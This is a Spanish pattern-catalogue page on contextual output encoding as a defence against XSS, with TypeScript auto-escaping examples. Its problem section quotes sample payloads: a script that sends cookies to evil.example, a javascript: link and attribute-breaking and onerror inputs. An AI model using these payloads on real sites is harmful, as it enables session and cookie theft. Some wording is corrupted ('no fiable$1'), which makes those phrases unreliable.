---
title: Codificación de salidas
slug: codificación-de-salidas
category: security
kind: pattern
summary: Codifica los datos no fiable$1 para el contexto exacto en el que se escriben (texto HTML, atributo, URL, JavaScript, CSS) en el momento de la salida, para que un intérprete solo pueda tratarlos como datos.
aliases:
  - Codificación contextual de salidas
  - Escape de salidas
  - Escape automático contextual
  - Output Encoding
  - Contextual Output Encoding
  - Output Escaping
  - Contextual Auto-Escaping
tags:
  - xss
  - injection
  - owasp
  - web
related:
  - validación-de-entradas
  - consulta-parametrizada
  - vista-de-plantilla
  - defensa-en-profundidad
  - seguro-por-defecto
  - caja-de-arena
---
# Codificación de salidas

## Resumen

La codificación de salidas convierte los datos no fiable$1 en una forma que el intérprete receptor (el analizador HTML de un navegador, un analizador de URLs, un motor de JavaScript) va a mostrar o guardar como texto literal y nunca ejecutar como código. La codificación depende del contexto exacto de salida, y ocurre en el punto de salida, no cuando llegan los datos. Es la defensa principal contra el [cross-site scripting](https://en.wikipedia.org/wiki/Cross-site_scripting) (XSS) y una técnica general contra la inyección en cualquier lenguaje basado en texto.

## También conocido como

Codificación contextual de salidas (contextual output encoding), escape de salidas (output escaping), escape automático contextual (contextual auto-escaping, cuando un motor de plantillas lo hace por ti).

## Intención

Mantener intacta la frontera entre código y datos cada vez que construyes texto para otro intérprete, transformando cada valor no fiable$1 para que no pueda cambiar la estructura del documento, comando o expresión en el que se incrusta.

## Problema

Toma la página de producto de una tienda que muestra reseñas de clientes. Cada reseña tiene un nombre visible, una calificación en estrellas, un cuerpo y un enlace opcional al sitio de quien la escribió. La primera plantilla concatena cadenas:

```typescript
const card = `<div class="review"><a href="${review.website}">${review.author}</a><p>${review.body}</p></div>`;
```

Alguien publica un cuerpo que contiene `<script>fetch('https://evil.example/?c='+document.cookie)</script>`. Cada comprador que abre la página ahora ejecuta el script del atacante dentro de tu origen, con acceso a su sesión, a su carrito y a cualquier página a la que pueda llegar. Otra persona pone como su sitio web `javascript:alert(document.domain)`, que se ejecuta cuando alguien hace clic en el nombre. Una tercera usa el nombre visible `" onmouseover="stealCart()`, rompiendo el atributo.

La primera reacción del equipo es quitar las etiquetas `<script>` cuando se guardan las reseñas. Los atacantes cambian a `<img src=x onerror=...>`. Después, el equipo quita los corchetes angulares, y una persona se queja de que «Yo <3 esta tetera» se convirtió en «Yo 3 esta tetera». Las mismas reseñas también alimentan una API JSON, un resumen por correo y una exportación CSV, cada uno con caracteres peligrosos distintos. Filtrar a la entrada no puede conocer todos los lugares adonde irán los datos.

## Contexto y fuerzas

- **Los datos y el código comparten un canal.** HTML, SQL, los comandos de shell y las URLs son todos texto donde la estructura se marca con caracteres especiales. Cualquier valor que contenga esos caracteres puede cambiar la estructura.
- **El peligro depende del contexto.** Una comilla doble es inofensiva en texto HTML y fatal dentro de un atributo entre comillas dobles. Dos puntos son inofensivos en una ruta y peligrosos al inicio de una URL.
- **Un valor va a muchas salidas.** El mismo cuerpo de reseña termina en HTML, JSON, correo y CSV. Solo el código que escribe cada salida conoce sus reglas.
- **Los datos legítimos contienen caracteres especiales.** Los nombres tienen apóstrofos, las reseñas tienen ampersands y corchetes angulares, y debes preservarlos.
- **Quienes desarrollan olvidan.** Una defensa que depende de acordarse de llamar a una función en cada interpolación tarde o temprano se va a saltar.
- **Algunas salidas deben permitir marcado.** Un editor de texto enriquecido produce HTML a propósito, y codificarlo lo rompería.

## Solución

En el punto donde los datos no fiable$1 se escriben en una salida estructurada, aplica el codificador de ese contexto exacto. El codificador reemplaza los caracteres que tienen significado en el contexto con una representación inerte: `<` pasa a ser `&lt;` en HTML, un espacio pasa a ser `%20` en un componente de URL, una comilla doble pasa a ser `\u0022` en una cadena de JavaScript. El intérprete decodifica la representación de vuelta al carácter original y lo trata como dato.

Los principales contextos HTML, según la OWASP XSS Prevention Cheat Sheet, son:

- **Texto del cuerpo HTML**: codifica `& < > " '` como [referencias de entidad de carácter](https://en.wikipedia.org/wiki/Character_encodings_in_HTML).
- **Valores de atributos HTML entre comillas**: el mismo conjunto, y siempre pon comillas al atributo.
- **Componentes de URL** (el valor de un parámetro de consulta): aplica [percent-encoding](https://en.wikipedia.org/wiki/Percent-encoding) con `encodeURIComponent`. Una URL completa que viene de una persona usuaria además necesita que su esquema se verifique contra una lista permitida (`https:`, `mailto:`), porque la codificación no hace segura a `javascript:`.
- **Datos de JavaScript**: serializa a JSON y escapa `<`, `>`, `&` y los separadores de línea U+2028 y U+2029, y después léelo de un bloque no ejecutable `<script type="application/json">`.
- **CSS**: evita poner datos no fiable$1 en contextos de estilo; cuando sea inevitable, usa una lista permitida estricta de valores.

Algunos contextos nunca son seguros para datos no fiable$1, sin importar cómo los codifiques: dentro del cuerpo de un `<script>` como código, en atributos de gestores de eventos, en nombres de etiquetas o atributos, y en comentarios HTML. Elimínalos del diseño.

Los participantes son:

- **Valor no fiable$1**: cualquier cosa que no se originó como una constante en tu código, incluidos los datos de tu propia base de datos.
- **Contexto de salida**: la posición en la gramática donde cae el valor.
- **Codificador**: una función específica de ese contexto.
- **Renderizador**: la plantilla o el constructor que conoce el contexto de cada valor y aplica el codificador correspondiente, idealmente de forma automática.

La codificación de salidas es prima de la [Consulta parametrizada](../consulta-parametrizada/). Ambas evitan que los datos se conviertan en código. Una consulta parametrizada envía los datos por un canal separado, así que no hace falta codificar; la codificación de salidas es lo que haces cuando no existe un canal separado, porque el formato de salida es una sola cadena. También es distinta de la [Validación de entradas](../validación-de-entradas/), que decide qué datos aceptas, y de la sanitización de HTML, que conserva a propósito parte del marcado y quita el resto.

## Estructura

```mermaid
flowchart LR
    DB[(Reviews DB)] -- raw text --> R[Renderer]
    R -- text context --> E1[HTML text encoder]
    R -- attribute context --> E2[Attribute encoder]
    R -- URL context --> E3[Scheme check and URL encoder]
    R -- script data --> E4[JSON serializer with escaping]
    E1 --> Page[HTML page]
    E2 --> Page
    E3 --> Page
    E4 --> Page
    DB -- raw text --> API[JSON API serializer]
    DB -- raw text --> CSV[CSV exporter with formula escaping]
```

La base de datos guarda el texto original, sin cambios. Cada camino de salida aplica su propia codificación al escribir. El renderizador HTML elige un codificador por interpolación, la API JSON se apoya en su serializador, y el exportador CSV se protege contra la inyección de fórmulas en hojas de cálculo. Ningún camino supone que otro ya hizo seguros los datos.

## Ejemplo

El enfoque más seguro es un mecanismo de plantillas que codifica por defecto, para que olvidarlo sea imposible y excluirse sea visible. Esta plantilla etiquetada en TypeScript trata cada valor interpolado como texto no fiable$1 a menos que ya sea un valor `SafeHtml` producido por el mismo módulo.

```typescript
const SAFE = Symbol("SafeHtml");

export interface SafeHtml { readonly [SAFE]: true; readonly value: string }

const trusted = (value: string): SafeHtml => ({ [SAFE]: true, value });
const isSafe = (v: unknown): v is SafeHtml => typeof v === "object" && v !== null && SAFE in v;

const HTML_ESCAPES: Record<string, string> = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };

export function encodeHtml(text: string): string {
  return text.replace(/[&<>"']/g, (ch) => HTML_ESCAPES[ch]!);
}

type Interpolation = string | number | SafeHtml | readonly SafeHtml[] | null | undefined;

export function html(strings: TemplateStringsArray, ...values: Interpolation[]): SafeHtml {
  let out = strings[0]!;
  values.forEach((v, i) => {
    if (Array.isArray(v)) out += v.map((item: SafeHtml) => item.value).join("");
    else if (isSafe(v)) out += v.value;
    else if (v !== null && v !== undefined) out += encodeHtml(String(v));
    out += strings[i + 1]!;
  });
  return trusted(out);
}

// URLs from users: allowlist the scheme, then encode for the attribute.
export function safeUrl(raw: string, fallback = "#"): string {
  try {
    const url = new URL(raw);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : fallback;
  } catch {
    return fallback;
  }
}

// Data for client-side scripts: JSON in a non-executable block, with HTML-significant characters escaped.
export function jsonScript(id: string, data: unknown): SafeHtml {
  const json = JSON.stringify(data)
    .replace(/</g, "\\u003c").replace(/>/g, "\\u003e").replace(/&/g, "\\u0026")
    .replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return trusted(`<script type="application/json" id="${encodeHtml(id)}">${json}</script>`);
}
```

La página de reseñas ahora se lee como una plantilla común. Cada valor se codifica a menos que alguien que programa pase a propósito un `SafeHtml`, y la única forma de obtener uno es a través de `html` o `jsonScript`. La URL que devuelve `safeUrl` sigue siendo una cadena simple, así que `html` también la codifica para el atributo.

```typescript
interface Review { id: string; author: string; rating: 1 | 2 | 3 | 4 | 5; body: string; website?: string }

function reviewCard(r: Review): SafeHtml {
  const name = r.website
    ? html`<a href="${safeUrl(r.website)}" rel="nofollow ugc noopener">${r.author}</a>`
    : html`<span>${r.author}</span>`;
  return html`<article class="review" data-review-id="${r.id}">
    <header>${name} rated it ${r.rating} of 5</header>
    <p>${r.body}</p>
  </article>`;
}

function reviewsSection(productSku: string, reviews: Review[]): string {
  return html`<section aria-label="Reviews for ${productSku}">
    ${reviews.map(reviewCard)}
    ${jsonScript("review-data", { sku: productSku, count: reviews.length })}
  </section>`.value;
}

const page = reviewsSection("KETTLE-01", [
  { id: "r1", author: "Dana O'Neil", rating: 5, body: "I <3 this kettle & so does my cat", website: "https://dana.example" },
  { id: "r2", author: "\" onmouseover=\"stealCart()", rating: 1, body: "<img src=x onerror=alert(1)>", website: "javascript:alert(1)" },
]);
// The second review renders as harmless visible text, and its link points to "#".
```

En el cliente, lee el JSON con `JSON.parse(document.getElementById("review-data")!.textContent!)` e inserta texto con `textContent`, nunca con `innerHTML`. Las APIs del DOM como `textContent` y `setAttribute` (para atributos comunes, que no son URLs) son destinos seguros que no necesitan codificación manual.

## Cuándo usarlo

- Cada vez que construyes HTML, XML, URLs, CSS o JavaScript que incluye cualquier valor que no está escrito como literal en tu código fuente.
- Al renderizar datos de tu propia base de datos. Los datos guardados vinieron de personas usuarias en algún momento, y el XSS almacenado es el tipo más dañino.
- Al generar correos, PDFs a partir de HTML, Markdown, filtros LDAP, archivos CSV o líneas de log que otra herramienta va a analizar.
- Al elegir un motor de plantillas o un framework de interfaz. Elige uno que codifique por defecto y haga llamativa la salida cruda.
- Cuando un valor pasa de un contexto a otro, como una URL incrustada dentro de un atributo, que necesita codificación en capas en el orden correcto.

## Cuándo no usarlo

- Para SQL. Usa la [Consulta parametrizada](../consulta-parametrizada/); escapar cadenas SQL a mano es frágil y depende del conjunto de caracteres y la configuración de la base de datos.
- Para comandos de shell donde puedes evitar la shell. Pasa un array de argumentos a la API de procesos en lugar de escapar una cadena de comando.
- En el momento de la entrada. Codificar a la entrada corrompe los datos guardados, codifica para un contexto mientras los datos van a muchos, y lleva a la doble codificación (`&amp;amp;`).
- Para HTML enriquecido proporcionado por personas usuarias que quieres renderizar como HTML. Usa un sanitizador de HTML que analice el marcado y conserve solo los elementos y atributos permitidos, o renderízalo en una [Caja de arena](../caja-de-arena/), como un iframe con sandbox.
- En lugares donde el DOM o un framework ya trata los valores como texto (`textContent`, los hijos de texto en JSX de React). Codificar otra vez produce códigos de entidad visibles.

## Ventajas y desventajas

| Ventajas | Desventajas |
| --- | --- |
| Neutraliza la inyección en el único punto que conoce el contexto | Cada contexto tiene sus propias reglas, y elegir el codificador equivocado es un bug silencioso |
| Preserva exactamente los datos originales en el almacenamiento | Cada camino de salida debe aplicarla; un solo camino olvidado es un agujero |
| Las plantillas con escape automático hacen que el camino seguro sea el predeterminado | Las salidas de emergencia para la salida cruda se abusan por comodidad |
| Funciona para datos de cualquier fuente, incluida tu propia base de datos | Los contextos anidados (una URL en un atributo en un script) son fáciles de hacer mal |
| Barata en tiempo de ejecución | No ayuda con el marcado permitido a propósito; la sanitización es otra herramienta |

La tensión central está entre la comodidad y la corrección en el momento de la salida. La codificación manual es flexible y falla la primera vez que alguien la olvida. La codificación automática y contextual es segura por defecto y a veces frustrante cuando necesitas salida cruda. Prefiere la automática, haz ruidosa la salida de emergencia (React la llama `dangerouslySetInnerHTML` por algo) y revisa cada uso.

## Notas de implementación

- **Prefiere el escape automático contextual.** Los motores que analizan la plantilla e infieren el contexto de cada interpolación (el `html/template` de Go, las Closure Templates de Google) detectan errores que un solo codificador HTML no ve.
- **Siempre pon comillas a los atributos.** Los valores de atributos sin comillas se pueden romper con un espacio, que un codificador de entidades para atributos entre comillas no escapa.
- **Valida los esquemas de las URLs.** `encodeURIComponent` codifica un componente; no hace nada para detener una URL `javascript:`. Analiza la URL y usa una lista permitida de esquemas.
- **Codifica exactamente una vez.** Mantén los datos crudos en el almacenamiento y codifica a la salida. Si ves `&amp;amp;`, alguien codificó dos veces.
- **Cuidado con CSV.** Los valores que empiezan con `=`, `+`, `-` o `@` se pueden ejecutar como fórmulas de hoja de cálculo. Ponles como prefijo una comilla simple o neutralízalos de otra forma en las exportaciones.
- **Añade una red de seguridad en el navegador.** Una [Content Security Policy](https://en.wikipedia.org/wiki/Content_Security_Policy) estricta y la API Trusted Types limitan el daño cuando falta la codificación. Son una segunda capa, no un reemplazo.
- **Prueba con datos hostiles.** Mantén un conjunto de cadenas maliciosas (comillas, corchetes angulares, URLs `javascript:`, U+2028) y renderiza cada plantilla con ellas en las pruebas.

## Usos conocidos

- React, Angular, Vue y Svelte tratan los valores interpolados como texto por defecto y exigen una API explícita, con un nombre llamativo, para insertar HTML crudo.
- El paquete `html/template` de Go hace escape automático contextual, eligiendo la codificación de HTML, atributo, URL, JavaScript o CSS por interpolación.
- Jinja2 (cuando el escape automático está activado, como hace Flask con las plantillas HTML), Twig, ERB en Ruby on Rails y Razor en ASP.NET Core escapan la salida por defecto.
- El proyecto OWASP Java Encoder ofrece codificadores específicos por contexto para aplicaciones Java.
- Los navegadores basados en Chromium implementan Trusted Types, que hace que los destinos peligrosos del DOM como `innerHTML` rechacen cadenas simples cuando la política está activa.

## Patrones relacionados

- [Validación de entradas](../validación-de-entradas/): estrecha lo que entra; la codificación de salidas neutraliza lo que sale. Necesitas ambas, y ninguna reemplaza a la otra.
- [Consulta parametrizada](../consulta-parametrizada/): el mismo objetivo para las bases de datos, logrado con un canal de datos separado en lugar de codificar.
- [Vista de plantilla](../vista-de-plantilla/): el patrón de presentación donde pertenece el escape automático.
- [Seguro por defecto](../seguro-por-defecto/): las plantillas con escape automático son el caso de libro de texto.
- [Defensa en profundidad](../defensa-en-profundidad/): combina la codificación con Content Security Policy y cookies HTTP-only.
- [Caja de arena](../caja-de-arena/): la alternativa cuando debes renderizar marcado no fiable$1 como marcado.

## Referencias y lecturas adicionales

- OWASP Cheat Sheet Series, «Cross Site Scripting Prevention Cheat Sheet». <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP Cheat Sheet Series, «DOM based XSS Prevention Cheat Sheet». <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- MITRE, «CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')». <https://cwe.mitre.org/data/definitions/79.html>
- MITRE, «CWE-116: Improper Encoding or Escaping of Output». <https://cwe.mitre.org/data/definitions/116.html>
- MDN Web Docs, «Trusted Types API». <https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API>
- MDN Web Docs, «Content-Security-Policy». <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- Tim Berners-Lee, Roy Fielding y Larry Masinter, «Uniform Resource Identifier (URI): Generic Syntax», RFC 3986, 2005. <https://www.rfc-editor.org/rfc/rfc3986>
- Michal Zalewski, *The Tangled Web: A Guide to Securing Modern Web Applications*, No Starch Press, 2011.
- Wikipedia, «Cross-site scripting». <https://en.wikipedia.org/wiki/Cross-site_scripting>
